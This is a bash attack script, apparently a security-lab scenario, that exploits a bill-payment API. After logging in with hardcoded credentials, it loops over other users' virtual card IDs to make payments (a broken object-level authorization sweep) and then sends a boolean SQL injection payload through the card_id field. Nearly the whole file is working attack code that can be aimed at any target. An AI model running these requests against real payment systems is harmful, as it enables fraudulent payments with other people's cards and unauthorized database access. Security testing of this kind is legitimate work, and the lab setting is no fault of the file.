#!/usr/bin/env bash
# BOLA + SQL injection against the bill-payment API (new, distinct fintech surface from
# the existing SQLi/BOLA scenarios). /api/bill-payments/create builds its virtual-card
# lookup as an f-string with the JSON-supplied card_id interpolated directly --
# "SELECT ... FROM virtual_cards WHERE id = {card_id}" -- with no parameterization and
# no ownership check, so a crafted card_id is both an IDOR (pay using someone else's
# card) and a SQL injection point (boolean/UNION payloads execute as real SQL).
TARGET=${1:-192.0.2.141}
echo "[SQLi-BOLA-BillPayments] Getting auth token..."
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[SQLi-BOLA-BillPayments] Enumerating bill categories and billers..."
curl -s --max-time 10 "http://$TARGET:8083/api/bill-categories" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2
curl -s --max-time 10 "http://$TARGET:8083/api/billers/by-category/1" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2

echo "[SQLi-BOLA-BillPayments] BOLA sweep: paying via card IDs not owned by this account..."
for cid in 1 2 3 4 5; do
  curl -s --max-time 10 -X POST "http://$TARGET:8083/api/bill-payments/create" \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d "{\"biller_id\":1,\"amount\":1,\"payment_method\":\"virtual_card\",\"card_id\":$cid}" \
    -o /dev/null -w "card_id=$cid -> %{http_code}\n"
done

echo "[SQLi-BOLA-BillPayments] SQL injection via card_id (boolean-based payload)..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/api/bill-payments/create" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"biller_id":1,"amount":1,"payment_method":"virtual_card","card_id":"1 OR 1=1"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -3
